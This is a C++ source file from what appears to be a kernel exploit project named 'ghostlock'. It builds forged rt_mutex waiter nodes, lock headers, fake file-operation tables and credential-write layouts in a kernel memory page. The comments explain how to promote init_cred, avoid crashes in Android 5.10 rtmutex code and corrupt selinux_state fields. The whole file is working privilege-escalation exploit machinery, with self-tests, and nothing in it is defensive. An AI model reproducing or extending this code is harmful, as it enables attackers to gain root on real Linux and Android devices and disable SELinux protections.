#include "memory/payload_builder.h"

#include <cstring>
#include <cstdlib>

#include <algorithm>
#include <array>
#include <cstddef>
#include <iterator>
#include <span>

using namespace ghostlock;

namespace {
    void store64(unsigned char *p, size_t off, uint64_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    uint64_t load64(const unsigned char *p, size_t off) {
        uint64_t value;
        memcpy(&value, p + off, sizeof(value));
        return value;
    }

    bool span_store64(std::span<std::byte> bytes, size_t offset,
                      uint64_t value) noexcept {
        if (offset > bytes.size() || sizeof(value) > bytes.size() - offset) {
            return false;
        }
        memcpy(bytes.data() + offset, &value, sizeof(value));
        return true;
    }
} // namespace

namespace ghostlock::memory {
    bool encode_compact_waiter(std::span<std::byte> waiter,
                               const WriteRequest &request,
                               const PayloadWriteLayout &layout) noexcept {
        if (waiter.size() < kCompactWaiterBytes) return false;
        if (layout.right) {
            return span_store64(waiter, 0x18, layout.right) &&
                   span_store64(waiter, 0x20, 0) &&
                   span_store64(waiter, 0x28, request.target);
        }
        return span_store64(waiter, 0x18, layout.parent) &&
               span_store64(waiter, 0x20, layout.right) &&
               span_store64(waiter, 0x28, layout.left);
    }

    bool encode_multicast_waiter(std::span<std::byte> buffer,
                                 size_t waiter_offset, size_t task_offset, size_t lock_offset,
                                 uintptr_t fake_task, uintptr_t fake_lock) noexcept {
        return span_store64(buffer, waiter_offset + task_offset, fake_task) &&
               span_store64(buffer, waiter_offset + lock_offset, fake_lock);
    }

    PayloadWriteLayout payload_write_layout(
        const WriteRequest *request, uintptr_t page_base,
        uintptr_t default_fops, uintptr_t credential_fops,
        uintptr_t init_cred_alias) {
        PayloadWriteLayout layout = {
            .fops = default_fops,
        };
        if (!request || request->mode == WriteMode::Disabled) return layout;

        if (request->preserve_child) {
            /* pass12 (PR#960 fix 4): Credential writes promote the *real*
             * init_cred: the compact erase also stores at child-8, and only
             * the live init_cred carries the SELinux security blob the kernel
             * later dereferences. A private copy inside the payload has
             * security==NULL and crashes as soon as the victim runs on the
             * copied credential. The resulting init_cred+8 side effect is
             * repaired by the W2b prebuilt route (SelectPolicy hook, fix 2).
             * NOTE: this tree already promoted init_cred_alias here; the PR
             * documents exactly this contract - ported as the comment. */
            layout.right = request->mode == WriteMode::Credential
                               ? init_cred_alias
                               : page_base + 0x100;
        }
        if (request->mode == WriteMode::Credential) {
            layout.fops = credential_fops;
            layout.needs_credential_copy = true;
        }
        layout.parent = request->target - 8;
        return layout;
    }

    void build_compact_waiter_payload(
        unsigned char *waiter, const WriteRequest *request,
        const PayloadWriteLayout *layout) {
        if (!waiter || !request || !layout) return;
        (void) encode_compact_waiter(
            {
                reinterpret_cast<std::byte *>(waiter),
                kCompactWaiterBytes
            },
            *request, *layout);
    }

    int32_t payload_write_layout_matches_request(
        const WriteRequest *request, const PayloadWriteLayout *layout) {
        if (!request || !layout || request->mode == WriteMode::Disabled) return 0;
        return request->preserve_child ? layout->right != 0 : layout->right == 0;
    }

    int32_t payload_write_layout_accepts_page(
        const WriteRequest *request, const PayloadWriteLayout *layout) {
        if (!payload_write_layout_matches_request(request, layout)) return 0;
        /* W1 stores its page-derived value across selinux_state fields. An even
     * byte 2 clears `initialized` and breaks every subsequent SID lookup. */
        if (request->mode == WriteMode::Zero && request->preserve_child &&
            ((layout->right >> 16) & 1) == 0 && !getenv("GL_ANY_PAGE"))
            return 0;
        return 1;
    }

    void build_multicast_waiter_payload(
        unsigned char *buffer, size_t waiter_offset, size_t task_offset,
        size_t lock_offset, uintptr_t fake_task, uintptr_t fake_lock) {
        if (!buffer) return;
        const size_t required = waiter_offset +
                                std::max(task_offset, lock_offset) + sizeof(uint64_t);
        (void) encode_multicast_waiter(
            {reinterpret_cast<std::byte *>(buffer), required}, waiter_offset,
            task_offset, lock_offset, fake_task, fake_lock);
    }

    bool build_rt_mutex_header(std::span<std::byte> header,
                               const RtMutexHeaderSpec &spec) noexcept {
        if (header.size() < kRtMutexHeaderBytes) return false;
        /* +0x00 wait_lock = 0: qspinlock unlocked (android12-5.10
         * __ARCH_SPIN_LOCK_UNLOCKED { .val = 0 }; _Q_LOCKED_VAL = 1). The
         * 8-byte store also clears the pad to +0x08. */
        if (!span_store64(header, 0x00, 0)) return false;
        /* rb_root.rb_node = the sentinel node: the tree is NEVER empty, so
         * rt_mutex_enqueue (rtmutex.c:272-292) always descends past it and
         * (with the sentinel's kRtMutexSentinelPrio) always inserts the
         * requeued waiter RIGHT - see the kRtMutexSentinelPrio contract. */
        if (!span_store64(header, 0x08, spec.waiter_node)) return false;
        /* pass6.7 (DIAGNOSIS12 §4): rb_leftmost = 0 - the EMPTY cache. The
         * walk's prerequeue snapshot (rtmutex.c:660) calls rt_mutex_top_waiter
         * (rtmutex_common.h:53-62) which returns NULL with ZERO dereferences
         * when rb_leftmost is NULL (the kernel's own `if (leftmost)` - the
         * cbz that skips the faulting +0x38 load in the pass6.6 Code:
         * window). Together with the sentinel prio this also keeps
         * rb_leftmost empty forever: the requeue inserts right and
         * rb_insert_color_cached (rbtree.h:135-140) only writes it on a
         * leftmost insert. The pass6.6 layout pointed rb_leftmost at the
         * sentinel and the walk's requeue moved it onto the kernel-stack
         * node - the pointer every later top_waiter consumed. */
        if (!span_store64(header, 0x10, 0)) return false;

        /* owner: 0 takes rt_mutex_adjust_prio_chain's [9] clean exit right
         * after the requeue (DIAGNOSIS10 §2). */
        return span_store64(header, 0x18, spec.owner);
    }

    bool build_rt_mutex_waiter_node(std::span<std::byte> node,
                                    const RtMutexWaiterSpec &spec) noexcept {
        if (node.size() < kRtMutexWaiterNodeBytes) return false;
        /* tree_entry: the verified single-node root encoding - rb_link_node
         * on an empty tree stores parent raw (NULL => 0, RED), then
         * __rb_insert's root case sets NULL|RB_BLACK: __rb_parent_color = 1
         * (RB_RED=0, RB_BLACK=1). Children NULL. */
        if (!span_store64(node, 0x00, 1)) return false;
        if (!span_store64(node, 0x08, 0)) return false;
        if (!span_store64(node, 0x10, 0)) return false;
        /* pi_tree_entry: RB_CLEAR_NODE self-parent (== &pi_tree_entry), so
         * rt_mutex_dequeue_pi's RB_EMPTY_NODE check early-returns. */
        if (!span_store64(node, 0x18, spec.node_va + 0x18)) return false;
        if (!span_store64(node, 0x20, 0)) return false;
        if (!span_store64(node, 0x28, 0)) return false;
        if (!span_store64(node, 0x30, spec.task)) return false;
        /* lock: rt_mutex_top_waiter's BUG_ON(w->lock != lock) invariant. */
        if (!span_store64(node, 0x38, spec.lock)) return false;
        if (!span_store64(node, 0x40, spec.prio)) return false;
        return span_store64(node, 0x48, 0);
    }

    namespace {
        /* Buffer offset of a kernel chunk offset under the active delta. */
        std::size_t plant_buf_off(std::uintptr_t page_off,
                                  long long delta) noexcept {
            return static_cast<std::size_t>(
                    (static_cast<long long>(page_off) - delta) &
                    static_cast<long long>(kRtMutexChunkMask));
        }

        std::uintptr_t plant_page_off(std::size_t buf_off,
                                      long long delta) noexcept {
            return static_cast<std::uintptr_t>(
                    (static_cast<long long>(buf_off) + delta) &
                    static_cast<long long>(kRtMutexChunkMask));
        }

        /* DIAGNOSIS11 §2.4 byte-untouched exclusions - the exact stamp
         * windows of BOTH payload layouts (their unstamped interior words
         * are protected too). Chunk-relative buffer offsets. */
        bool plant_excluded(std::size_t buf_off) noexcept {
            struct Range {
                std::size_t lo;
                std::size_t hi;
            };
            constexpr Range kExclude[] = {
                {0x100, 0x118},   /* VALUE node (TCP home) */
                {0xe80, 0xea0},   /* legacy lock header */
                {0xf80, 0x11f0},  /* fops table + cred copy + W0 waiter */
                {0x1240, 0x1280}, /* right/left VALUE nodes */
                {0x1280, 0x1bc0}, /* fake task stamps (select) */
                {0x5800, 0x6140}, /* fake task stamps (TCP) */
                {0x6800, 0x6900}, /* cred copy (TCP) */
            };
            for (const Range &r : kExclude) {
                if (buf_off >= r.lo && buf_off < r.hi) return true;
            }
            return false;
        }

        bool plant_owned_window(std::size_t buf_off,
                                long long payload_delta) noexcept {
            /* The whole slot area and node area hold per-slot plants (their
             * windows are verified separately); the legacy header window is
             * inside the buffer-space exclusions (0xe80-0x1bc0). */
            const std::uintptr_t page_off = plant_page_off(buf_off, payload_delta);
            return (page_off >= kRtMutexSlotAreaLo &&
                    page_off < kRtMutexSlotAreaHi) ||
                   (page_off >= kRtMutexNodeAreaLo &&
                    page_off < kRtMutexNodeAreaHi);
        }
    } // namespace

    void fill_plant_canaries(std::span<std::byte> chunk,
                             long long payload_delta) noexcept {
        for (std::size_t off = 0; off + 8 <= chunk.size(); off += 8) {
            if (plant_excluded(off)) continue;
            (void) span_store64(
                    chunk, off,
                    rt_mutex_canary(plant_page_off(off, payload_delta)));
        }
    }

    bool plant_rt_mutex(std::span<std::byte> chunk,
                        const RtMutexPlantSpec &spec) noexcept {
        const std::size_t lock_off =
                plant_buf_off(spec.lock_va - spec.page_base, spec.payload_delta);
        if (lock_off + 0x40 > chunk.size()) return false;
        const RtMutexHeaderSpec header{spec.header_node, 0};
        if (!build_rt_mutex_header(
                    chunk.subspan(lock_off, kRtMutexHeaderBytes), header)) {
            return false;
        }
        /* The slot tail is walk-visible-unknown (DIAGNOSIS11 §2.1): canary. */
        for (std::size_t k = kRtMutexHeaderBytes; k < 0x40; k += 8) {
            (void) span_store64(
                    chunk, lock_off + k,
                    rt_mutex_canary(plant_page_off(lock_off + k,
                                                   spec.payload_delta)));
        }
        if (spec.node_va == 0) return true; /* legacy: W0 is stamped elsewhere */
        const std::size_t node_off =
                plant_buf_off(spec.node_va - spec.page_base, spec.payload_delta);
        if (node_off + kRtMutexWaiterNodeBytes > chunk.size()) return false;
        const RtMutexWaiterSpec node{spec.node_va, spec.lock_va, spec.task_va,
                                     spec.prio};
        return build_rt_mutex_waiter_node(
                chunk.subspan(node_off, kRtMutexWaiterNodeBytes), node);
    }

    RtMutexPlantCheck check_rt_mutex_plant(
            std::span<const std::byte> chunk,
            const RtMutexPlantSpec &spec) noexcept {
        const RtMutexPlantCheck ok{0, "ok", true};
        if (chunk.size() < kRtMutexChunkMask) return {0, "chunk", false};
        const std::size_t lock_off =
                plant_buf_off(spec.lock_va - spec.page_base, spec.payload_delta);
        if (lock_off + 0x40 > chunk.size()) return {0, "lock_header", false};
        /* 1. the lock header window (header + canary tail) */
        unsigned char exp[0x40] = {};
        const RtMutexHeaderSpec header{spec.header_node, 0};
        (void) build_rt_mutex_header(
                {reinterpret_cast<std::byte *>(exp), kRtMutexHeaderBytes},
                header);
        for (std::size_t k = kRtMutexHeaderBytes; k < 0x40; k += 8) {
            const std::uint64_t c =
                    rt_mutex_canary(plant_page_off(lock_off + k,
                                                   spec.payload_delta));
            std::memcpy(exp + k, &c, 8);
        }
        for (std::size_t i = 0; i < 0x40; i++) {
            if (static_cast<unsigned char>(chunk[lock_off + i]) != exp[i]) {
                return {lock_off + i, "lock_header", false};
            }
        }
        /* 2. the planted node (legacy: the W0 stamps are byte-untouched) */
        if (spec.node_va != 0) {
            unsigned char nexp[kRtMutexWaiterNodeBytes] = {};
            const RtMutexWaiterSpec node{spec.node_va, spec.lock_va,
                                         spec.task_va, spec.prio};
            (void) build_rt_mutex_waiter_node(
                    {reinterpret_cast<std::byte *>(nexp), sizeof nexp}, node);
            const std::size_t node_off =
                    plant_buf_off(spec.node_va - spec.page_base,
                                  spec.payload_delta);
            if (node_off + sizeof nexp > chunk.size()) {
                return {node_off, "waiter_node", false};
            }
            for (std::size_t i = 0; i < sizeof nexp; i++) {
                if (static_cast<unsigned char>(chunk[node_off + i]) !=
                    nexp[i]) {
                    return {node_off + i, "waiter_node", false};
                }
            }
        }
        /* 3. the whole canary surface (field-precise recycle evidence) */
        for (std::size_t off = 0; off + 8 <= chunk.size(); off += 8) {
            if (plant_excluded(off) ||
                plant_owned_window(off, spec.payload_delta)) {
                continue;
            }
            std::uint64_t want =
                    rt_mutex_canary(plant_page_off(off, spec.payload_delta));
            std::uint64_t got = 0;
            std::memcpy(&got, chunk.data() + off, 8);
            if (got != want) return {off, "canary", false};
        }
        return ok;
    }

    std::size_t rt_mutex_plant_diffs(
            std::span<const std::byte> chunk, const RtMutexPlantSpec &spec,
            RtMutexPlantDiff *out, std::size_t cap) noexcept {
        std::size_t n = 0;
        const auto push = [&](const char *field, std::size_t off,
                              std::uint64_t want, std::uint64_t got) {
            if (out != nullptr && n < cap) out[n] = {field, off, want, got};
            n++;
        };
        if (chunk.size() < kRtMutexChunkMask) {
            push("chunk", 0, 0, chunk.size());
            return n;
        }
        /* 1. the lock header window (header + canary tail) - word view */
        const std::size_t lock_off =
                plant_buf_off(spec.lock_va - spec.page_base, spec.payload_delta);
        unsigned char exp[0x40] = {};
        const RtMutexHeaderSpec header{spec.header_node, 0};
        (void) build_rt_mutex_header(
                {reinterpret_cast<std::byte *>(exp), kRtMutexHeaderBytes},
                header);
        for (std::size_t k = kRtMutexHeaderBytes; k < 0x40; k += 8) {
            const std::uint64_t c =
                    rt_mutex_canary(plant_page_off(lock_off + k,
                                                   spec.payload_delta));
            std::memcpy(exp + k, &c, 8);
        }
        if (lock_off + 0x40 <= chunk.size()) {
            for (std::size_t k = 0; k < 0x40; k += 8) {
                std::uint64_t want = 0, got = 0;
                std::memcpy(&want, exp + k, 8);
                std::memcpy(&got, chunk.data() + lock_off + k, 8);
                if (want != got) push("lock_header", lock_off + k, want, got);
            }
        } else {
            push("lock_header", lock_off, 0, 1);
        }
        /* 2. the planted node window */
        if (spec.node_va != 0) {
            unsigned char nexp[kRtMutexWaiterNodeBytes] = {};
            const RtMutexWaiterSpec node{spec.node_va, spec.lock_va,
                                         spec.task_va, spec.prio};
            (void) build_rt_mutex_waiter_node(
                    {reinterpret_cast<std::byte *>(nexp), sizeof nexp}, node);
            const std::size_t node_off =
                    plant_buf_off(spec.node_va - spec.page_base,
                                  spec.payload_delta);
            for (std::size_t k = 0; k < sizeof nexp; k += 8) {
                std::uint64_t want = 0, got = 0;
                std::memcpy(&want, nexp + k, 8);
                std::memcpy(&got, chunk.data() + node_off + k, 8);
                if (want != got) push("waiter_node", node_off + k, want, got);
            }
        }
        /* 3. the canary surface (every unowned word) */
        for (std::size_t off = 0; off + 8 <= chunk.size(); off += 8) {
            if (plant_excluded(off) ||
                plant_owned_window(off, spec.payload_delta)) {
                continue;
            }
            std::uint64_t want =
                    rt_mutex_canary(plant_page_off(off, spec.payload_delta));
            std::uint64_t got = 0;
            std::memcpy(&got, chunk.data() + off, 8);
            if (got != want) push("canary", off, want, got);
        }
        return n;
    }

    std::uint64_t rt_mutex_plant_rb_leftmost(
            std::span<const std::byte> chunk, const RtMutexPlantSpec &spec,
            bool *valid) noexcept {
        if (valid != nullptr) *valid = false;
        if (chunk.size() < kRtMutexChunkMask) return 0;
        const std::size_t lock_off =
                plant_buf_off(spec.lock_va - spec.page_base, spec.payload_delta);
        if (lock_off + 0x18 > chunk.size()) return 0;
        std::uint64_t v = 0;
        std::memcpy(&v, chunk.data() + lock_off + 0x10, 8);
        if (valid != nullptr) *valid = true;
        return v;
    }

    std::size_t rt_mutex_plant_buf_off(
            std::uintptr_t kernel_va, std::uintptr_t page_base,
            long long payload_delta) noexcept {
        return plant_buf_off(kernel_va - page_base, payload_delta);
    }

    int32_t payload_builder_fixed_vector_test(void) {
        static const struct {
            uintptr_t target;
            WriteMode mode;
            int32_t leaf;
            uintptr_t expected_pc;
            uintptr_t expected_left;
        } vectors[] = {
            {
                0xffffff8000123000ULL, WriteMode::Zero, 1,
                0xffffff8000122ff8ULL, 0
            },
            {
                0xffffff8000124000ULL, WriteMode::Zero, 0,
                0xffffff8800210100ULL, 0xffffff8000124000ULL
            },
            {
                0xffffff8000125000ULL, WriteMode::Credential, 0,
                0xffffff802abfd588ULL, 0xffffff8000125000ULL
            },
        };
        const uintptr_t page = 0xffffff8800210000ULL;
        const uintptr_t init_cred = 0xffffff802abfd588ULL;
        for (size_t i = 0; i < std::size(vectors); ++i) {
            std::array<unsigned char, kCompactWaiterBytes> current{};
            const WriteRequest request = WriteRequest::make(
                vectors[i].target, vectors[i].mode, vectors[i].leaf != 0);
            PayloadWriteLayout layout = payload_write_layout(
                &request, page, 0x1111, 0x2222, init_cred);
            build_compact_waiter_payload(current.data(), &request, &layout);
            if (load64(current.data(), 0x18) != vectors[i].expected_pc ||
                load64(current.data(), 0x20) != 0 ||
                load64(current.data(), 0x28) != vectors[i].expected_left ||
                !payload_write_layout_matches_request(&request, &layout) ||
                !payload_write_layout_accepts_page(&request, &layout))
                return 0;
        }
        const WriteRequest w1 = WriteRequest::make(
            0xffffff8000124000ULL, WriteMode::Zero, false);
        PayloadWriteLayout rejected = payload_write_layout(
            &w1, 0xffffff8800200000ULL, 0x1111, 0x2222, init_cred);
        if (payload_write_layout_accepts_page(&w1, &rejected)) return 0;
        rejected.right = 0;
        if (payload_write_layout_matches_request(&w1, &rejected)) return 0;

        std::array < unsigned char, 0x80 > legacy_stamp{};
        std::array < unsigned char, 0x80 > current_stamp{};
        store64(legacy_stamp.data(), 0x20 + 0x28, 0xffffff8800005800ULL);
        store64(legacy_stamp.data(), 0x20 + 0x30, 0xffffff8800001000ULL);
        build_multicast_waiter_payload(
            current_stamp.data(), 0x20, 0x28, 0x30,
            0xffffff8800005800ULL, 0xffffff8800001000ULL);
        if (memcmp(legacy_stamp.data(), current_stamp.data(),
                   legacy_stamp.size()) != 0)
            return 0;
        std::byte undersized[0x2f]{};
        if (encode_compact_waiter(undersized, w1, rejected)) return 0;
        /* Multicast geometry that would run past the supplied span is rejected
     * instead of written out of bounds. */
        std::array<std::byte, 0x40> multicast_small{};
        if (encode_multicast_waiter(
            multicast_small, 0x20, 0x28, 0x30, 0x1111, 0x2222))
            return 0;
        return 1;
    }
} // namespace ghostlock::memory
